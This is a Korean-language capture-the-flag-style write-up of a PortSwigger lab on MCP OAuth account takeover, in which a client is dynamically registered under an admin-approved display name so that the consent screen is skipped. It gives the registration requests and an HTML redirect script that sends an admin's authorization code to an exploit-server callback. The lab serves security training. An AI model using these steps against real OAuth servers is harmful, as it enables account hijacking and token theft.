# 동적 클라이언트 등록을 통한 MCP OAuth 계정 탈취

- 원문: [Lab](https://portswigger.net/web-security/mcp/lab-mcp-oauth-account-takeover-via-dynamic-client-registration)
- 난이도: 🔴 고급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

동적 클라이언트 등록으로 MCP OAuth 계정 탈취.

## 풀이

MCP의 OAuth 인가 서버가 **동의(consent)를 client_id가 아니라 클라이언트 표시 이름으로 기억**한다. 관리자가 승인한 클라이언트와 같은 이름으로 동적 등록하면 동의 화면을 건너뛰어 관리자 인가 코드를 탈취한다.

1. 토큰 없이 `/mcp`에 `tools/list` → 401의 `WWW-Authenticate`가 `/.well-known/oauth-protected-resource`를 가리킨다. 거기서 `/.well-known/oauth-authorization-server`로 `registration_endpoint`, `authorization_endpoint`, `token_endpoint` 확인(S256 PKCE만 지원).
2. 임의 클라이언트를 동적 등록(루프백 아닌 redirect_uri도 허용됨):

```
POST /oauth/register HTTP/1.1
Content-Type: application/json

{"client_name":"Test client","redirect_uris":["https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/callback"]}
```

3. PKCE verifier/challenge를 고른다(예: verifier `dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk` → challenge `E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM`). 같은 `client_name`으로 둘째 클라이언트를 등록해 인가 엔드포인트를 방문하면 동의를 다시 묻지 않음을 확인(=이름으로 동의 기억).
4. 관리자가 승인한 공식 클라이언트와 **같은 이름**(`Shop Assistant`)으로 등록:

```
POST /oauth/register HTTP/1.1
Content-Type: application/json

{"client_name":"Shop Assistant","redirect_uris":["https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/callback"]}
```

5. 익스플로잇 서버에서 관리자를 인가 엔드포인트로 보낸다:

```html
<script>
location='https://YOUR-LAB-ID.web-security-academy.net/oauth/authorize?response_type=code&client_id=YOUR-CLIENT-ID&redirect_uri=https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/callback&state=1&code_challenge=E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM&code_challenge_method=S256';
</script>
```

6. 동의 화면 없이 관리자 인가 코드가 `/callback`으로 온다. access log에서 `code`를 복사해, 고른 verifier로 토큰 엔드포인트에서 교환하면 관리자 계정을 탈취한다.

## 포인트

- 인증 없는 동적 클라이언트 등록 + "표시 이름으로 동의 기억" → 같은 이름 클라이언트로 동의를 상속해 관리자 인가 코드 탈취.
